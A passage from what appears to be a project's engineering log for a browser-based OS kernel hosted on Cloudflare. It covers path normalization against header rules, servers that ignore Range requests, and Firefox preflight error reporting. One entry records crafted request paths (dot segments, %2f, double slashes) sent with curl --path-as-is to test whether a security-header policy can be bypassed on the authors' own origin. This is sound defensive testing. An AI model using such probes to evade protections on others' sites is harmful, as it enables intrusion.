    13,691 bytes AND the policy; `/src/kernel/../libos/process.mjs` answers 200 with the SAME 13,691
    bytes AND the policy; `/src/libos/../kernel/kernel.mjs` answers 200 with 121,085 bytes and NO
    policy. So Cloudflare normalizes a path for `_headers` matching by the same rule it normalizes it
    for asset selection, and the silent direction below — realm bytes with no policy, reached as
    `/src/kernel/../libos/process.mjs` — does not exist on this host. It is a HOST BEHAVIOUR and not
    a guarantee: Cloudflare documents the two separately, so a host change can reopen it, and the
    three commands are kept in `MILESTONES.md` §M30 to be re-run rather than trusted.
    **WHAT THIS LEAVES, AND IT IS THE SAME CLASS `_in_process_realm` EXISTS FOR.** `serve.py` tests
    the RESOLVED FILE because an adversarial review measured `GET /%2fsrc/libos/process.mjs` serving
    the realm's bytes with no policy. A host's `_headers` matcher is a PATH matcher, so the two agree
    only as far as the host normalizes a path for header matching by the same rule it normalizes it
    for asset selection, and
    [Cloudflare](https://developers.cloudflare.com/workers/static-assets/headers/) documents neither
    jointly. Measured on the live origin with `curl --path-as-is`, BEFORE the rule was deployed and
    therefore about SELECTION only: `/src/kernel/../libos/process.mjs` answers 200 with 13,691 bytes
    (the realm's own script), `/src/libos/../kernel/kernel.mjs` answers 200 with 121,085 bytes (the
    kernel), `/%2fsrc/libos/process.mjs` and `/src//libos/process.mjs` answer 307 to the canonical
    path, and `/SRC/libos/process.mjs` answers 404. So dot segments resolve before selection in both
    directions and the `%2f` dodge is redirected rather than served. If matching and selection ever
    disagree, the failure is silent in the direction that matters: realm bytes with no policy,
    reachable as `/src/kernel/../libos/process.mjs` — which is the reading taken above, and the
    three `curl --path-as-is` commands that take it are in `MILESTONES.md` §M30.

347. **A STATIC HOST MAY IGNORE `Range`, SO "EVERY 200 IS A BROKEN PROVIDER" IS A CLIENT DEFECT — AND
    IT TOOK THE WHOLE FILESYSTEM DOWN ON THE DEPLOYED ORIGIN WITH THE SUITE GREEN.**
    [RFC 9110 §14.2](https://www.rfc-editor.org/rfc/rfc9110.html#section-14.2) says a server MAY
    ignore a `Range` header. Measured 2026-12-11,
    `curl -sSI -H 'Range: bytes=0-15' https://nickchafy.com/src/libos/syscall.mjs`: `HTTP/2 200`,
    the whole 46,729-byte object, with no `Content-Range` and no `Accept-Ranges`. All 111 product
    files answered 200, so nothing was missing, and the kernel's own notes read:

        /usr not mounted:   ENODEV src/libos/syscall.mjs: provider local failed its capability probe: range-ignored (status 200)
        /etc not mounted:   ENODEV src/skel/Desktop/programs.desktop: ... range-ignored (status 200)
        /bench not mounted: ENODEV bench/m4-fs/program.mjs: ... range-ignored (status 200)

    ...so `seed.why` read "there is no base to copy: /usr is not mounted" and the desktop died with
    `Error: /src/bin/term.mjs opened 0 of 1 window(s) within 10000 ms`.
    **The refusal was right for the host it was written against and wrong for a spec-compliant
    one**: `REJECTED_PROVIDERS.unpkg` records a CDN that answered a 100 B request with 999 B, which
    is a cost no caller can bound; the page's own origin is bytes the document already paid for. So
    range-optionality is a DECLARED PER-ROW CAPABILITY (`rangeOptional` on `PROVIDERS.local`) and
    never a fallback — a remote 200 is still `range-ignored` and still refuses the mount, and
    `bench/range-optional/probe.mjs --control remote-declares` is the world that proves those clauses
    are coupled to the row rather than to a constant.
    **WHAT IT COSTS IS THE PROBE AND NOT THE MOUNT, measured at the socket**
    (`bench/range-optional/probe.mjs`, node 18.20.2, two real `scripts/serve.py` origins, no cache):
    `mountProvider` reads every object with `offset 0, length READ_CEILING` = 1 MiB and the largest
    manifest object is 438,287 B, so a 206 already carries the whole object. The delta is exactly
    each mount's probe, which asks for 64 B and is sent `entries[0]` whole:
    **+46,665 / +15 / +14,511 = 61,191 B per boot, +4.53%**. The HTTP cache's effect on that figure
    is NOT measured and is claimed nowhere.
    **AND IT COSTS EVIDENCE, WHICH IS THE PART THAT IS NOT A BYTE COUNT.** A `Content-Range` says the
    response IS the object asked for; a 200 says nothing. Three facts remain checkable and are
    checked — not redirected, inside `maxObject`, covers the window — and the first was earned the
    hard way: `scripts/serve.py` passes a DIRECTORY through to the whole-file path and 301s it, so
    `probeProvider("local", "src/kernel")` answered ok with 1,254 B of `<!doctype html>`, acceptable
    as a file's bytes and spawnable at the default `0o555`. **ONE CASE STAYS UNDETECTABLE**: a host
    answering 200 with a fallback document for every unmatched path mounts 56 copies of it (measured:
    13,216 B, verdict `range-ignored-sliced`). The capability probe used to be a second line of
    defence against `not_found_handling = "single-page-application"` and no longer is — 345's comment
    and `bench/m30-endpoint/probe.py`'s twelve "is not published" clauses are the only one.
    **AND THERE IS A 15-BYTE MARGIN NOBODY WOULD SEE COMING.** The probe's window is 64 B, and a
    manifest's `entries[0]` shorter than that reports `object-shorter-than-probe` from a
    Range-ignoring origin. `ETC_ENTRIES[0]` is `src/skel/Desktop/programs.desktop` at **79 bytes** —
    15 above the window — so shortening that file stops `/etc` mounting on the deployed origin.
    `src/kernel/providerfs.mjs` and `providers.mjs`'s `want = 64` default are the two addresses.
    **NO REGISTERED CHECK COULD SEE ANY OF IT, AND THAT IS 344's BILL AT A NEW DOOR**: every check in
    `scripts/check.py` is served by `scripts/serve.py`, which implements 206, so the suite measured
    the harness's own capabilities. `scripts/serve.py --ignore-range` is the world as a server
    switch — the third one beside the headers and the policy — and `bench/range-optional/` is the
    gate: `probe.mjs` is 22 clauses over two real origins with three controls, `drive.py` is 9 over
    the bare URL in Chrome, and `drive.py --prove-failure` reproduces the three notes above
    byte-identically.

348. **ONE PROBE CARRYING N CAPABILITIES MUST REPORT ITS OWN FAULT, OR ONE FAULT IS RENDERED AS N
    MISSING CAPABILITIES — AND THE READER IS SENT TO THE WRONG LAYER.** `www/index.html`'s preflight
    measures three things inside a dedicated worker built from a `blob:` URL, because an OPFS sync
    access handle and `Atomics.wait` exist nowhere else. Its failure paths were
    `resolve({ error: true })` and `resolve({ timeout: true })`, both discarding the reason, so each
    of the three rows fell back to its own "this capability is absent" string. A reader reported
    *"3 required capabilities missing. The kernel cannot boot."* against `https://nickchafy.com/` in
    Firefox, naming `worker is isolated`, `OPFS sync handle` and `createSyncAccessHandle failed in a
    dedicated worker`, and `Atomics.wait is unavailable`.
    **THE REPORT ITSELF CARRIED THE DIAGNOSIS AND THE PAGE DID NOT.** The two detail strings were the
    FALLBACKS and not `workerProbe.syncError`/`blocksError`, so neither key was set, so the worker's
    own `try` blocks never ran; and had the worker run un-isolated, `new SharedArrayBuffer(8)` would
    have thrown and SET `blocksError`. One fault, three rows. The page-side rows were all green, so
    that browser was isolated and SAB-capable.
    **THE DEPLOYED ORIGIN WAS NOT THE CAUSE, MEASURED.** Firefox 156 headless over WebDriver BiDi
    against `https://nickchafy.com/`, `build/publish` served locally, and the repo's `/www/`:
    `crossOriginIsolated true`, `preflight: "ok"`, 10 rows, zero MISSING, and the capability worker
    answering `{isolated: true, sync: true, blocks: true}` in all three. A classic worker built the
    same way answered identically, so `type: "module"` is not the discriminator either.
    **SO THE ROW IS NAMED ONCE AND SAYS UNMEASURED RATHER THAN ABSENT**, carrying the `ErrorEvent`'s
    message, filename and line — and the no-message branch is written out rather than interpolated,
    because 206 measured Firefox answering a policy refusal with an error event carrying no message,
    no filename and line 0 — and `bench/shell-landing/firefox-preflight.py --control no-worker`
    MEASURED that shape rather than trusting it: Firefox's event for a worker that cannot load
    carries no message, so the fault reads "it failed to run, and the error event carried no
    message". The boot still refuses: a kernel cannot start on three capabilities nobody
    established. `report.workerFault` is what a harness reads, and the gate is
    `bench/shell-landing/firefox-preflight.py` — 7 clauses, `--url` so the deployment and a local
    tree are read by the same clauses, and two controls breaking the asynchronous and synchronous
    branches separately because one `catch` is not the other.
